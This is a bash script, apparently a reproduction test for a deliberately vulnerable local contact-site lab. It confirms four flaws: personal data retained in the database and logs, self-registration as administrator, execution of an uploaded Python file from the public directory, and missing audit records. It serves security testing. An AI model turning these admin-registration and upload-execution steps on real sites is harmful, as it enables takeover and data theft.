#!/usr/bin/env bash
# 脆弱な main 構成で、4つの構造要因がそろっていることを手元（127.0.0.1）だけで確かめる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25060}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

# http METHOD PATH OUTFILE [TOKEN] [JSON_BODY] -> HTTP ステータスを標準出力へ
http() {
  local method="$1" path="$2" out="$3" token="${4:-}" body="${5:-}"
  local args=(-s -o "$out" -w '%{http_code}' -m 10 -X "$method")
  [[ -n "$token" ]] && args+=(-H "Authorization: Bearer ${token}")
  [[ -n "$body" ]] && args+=(-H "Content-Type: application/json" --data-binary "$body")
  curl "${args[@]}" "${BASE_URL}${path}" || echo "000"
}

json_get() { python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8")); print(d.get(sys.argv[2],""))' "$1" "$2"; }

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-contact-site-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "jusnity-contact-site-lab did not become ready on ${BASE_URL} (another service on this port?)"

audit_before="$(docker compose exec -T records sh -c 'cat /data/audit.jsonl | wc -l' | tr -d '[:space:]')"
[[ "$audit_before" =~ ^[0-9]+$ ]] || fail "could not read records audit store (got '${audit_before}')"

echo "=== [1] Layer 1: contact form PII is kept inside the site environment (DB mail log + container log) ==="
email="repro.${RUN_ID}@example.invalid"
code="$(http POST /api/contact "$TMP_DIR/contact.json" "" "{\"name\":\"山田 太郎\",\"email\":\"${email}\",\"address\":\"東京都サンプル区9-9-9\",\"phone\":\"090-0000-0099\",\"message\":\"REPRO-${RUN_ID}\"}")"
[[ "$code" == "201" ]] || fail "contact form expected 201, got ${code}"
db_hit="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM contact_mail_log WHERE sender_email = '${email}' AND sender_phone = '090-0000-0099';" | tr -d '[:space:]')"
seed_cnt="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM contact_mail_log WHERE receipt_id LIKE 'R-seed%';" | tr -d '[:space:]')"
[[ "$db_hit" == "1" && "$seed_cnt" == "6" ]] || fail "expected new submission (1) and 6 past submissions in site DB, got new=${db_hit} past=${seed_cnt}"
if ! docker compose logs --no-color api 2>/dev/null | grep -qF -- "$email"; then
  fail "expected the mail body to be written to the api container log"
fi
echo "REPRODUCED [1]: site DB keeps the new inquiry + 6 past inquiries in full, and the api log holds the mail body."

echo "=== [2] Layer 2: anyone can self-register an administrator account ==="
intruder="lab_intruder_${RUN_ID}"
code="$(http POST /api/register "$TMP_DIR/reg.json" "" "{\"username\":\"${intruder}\",\"password\":\"Intruder-Pass-2026\",\"role\":\"administrator\"}")"
[[ "$code" == "201" && "$(json_get "$TMP_DIR/reg.json" role)" == "administrator" ]] || fail "expected self-registration as administrator (code=${code})"
code="$(http POST /api/login "$TMP_DIR/login.json" "" "{\"username\":\"${intruder}\",\"password\":\"Intruder-Pass-2026\"}")"
[[ "$code" == "200" ]] || fail "intruder login expected 200, got ${code}"
tok="$(json_get "$TMP_DIR/login.json" token)"
code="$(http GET /admin/api/mail-log "$TMP_DIR/maillog.json" "$tok")"
[[ "$code" == "200" ]] || fail "intruder admin mail-log expected 200, got ${code}"
grep -qF "山田 太郎" "$TMP_DIR/maillog.json" || fail "expected mail-log to expose stored names"
echo "REPRODUCED [2]: self-registered '${intruder}' as administrator and read the stored mail log."

echo "=== [3] Layer 3: an uploaded .py file is executed from the public directory ==="
probe_b64="$(printf 'def render():\n    return "LAB_BD_" + str(6 * 7) + "_EXECUTED"\n' | base64 | tr -d '\n')"
code="$(http POST /admin/api/media "$TMP_DIR/up.json" "$tok" "{\"filename\":\"lab_probe_${RUN_ID}.py\",\"content_b64\":\"${probe_b64}\"}")"
[[ "$code" == "201" ]] || fail "probe upload expected 201, got ${code}"
url="$(json_get "$TMP_DIR/up.json" url)"
code="$(http GET "$url" "$TMP_DIR/probe.html")"
[[ "$code" == "200" ]] && grep -qF "LAB_BD_42_EXECUTED" "$TMP_DIR/probe.html" || fail "expected uploaded probe to be executed at ${url} (code=${code})"
writable="$(docker compose exec -T api python3 -c 'import os; d=os.path.realpath("/proc/1/cwd"); p=os.path.join(d,".lab_write_probe")
try:
    open(p,"w").close(); os.remove(p); print("writable")
except OSError:
    print("readonly")')"
[[ "$writable" == "writable" ]] || fail "expected the app code directory to be writable by the app process"
echo "REPRODUCED [3]: '${url}' was executed (LAB_BD_42_EXECUTED) and the code directory is writable."

echo "=== [4] Layer 4: none of the above left a security record outside the site ==="
code="$(http POST /api/login "$TMP_DIR/bad.json" "" '{"username":"lab_admin","password":"Wrong-Pass-For-Repro"}')"
[[ "$code" == "401" ]] || fail "wrong-password login expected 401, got ${code}"
audit_after="$(docker compose exec -T records sh -c 'cat /data/audit.jsonl | wc -l' | tr -d '[:space:]')"
[[ "$audit_after" == "$audit_before" ]] || fail "expected no new audit records on vulnerable main (before=${audit_before}, after=${audit_after})"
audit_tables="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM information_schema.tables WHERE table_schema='public' AND table_name ILIKE '%audit%';" | tr -d '[:space:]')"
[[ "$audit_tables" == "0" ]] || fail "expected no audit table in the site DB, got ${audit_tables}"
echo "REPRODUCED [4]: account creation, admin use, upload and failed login left 0 security records."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
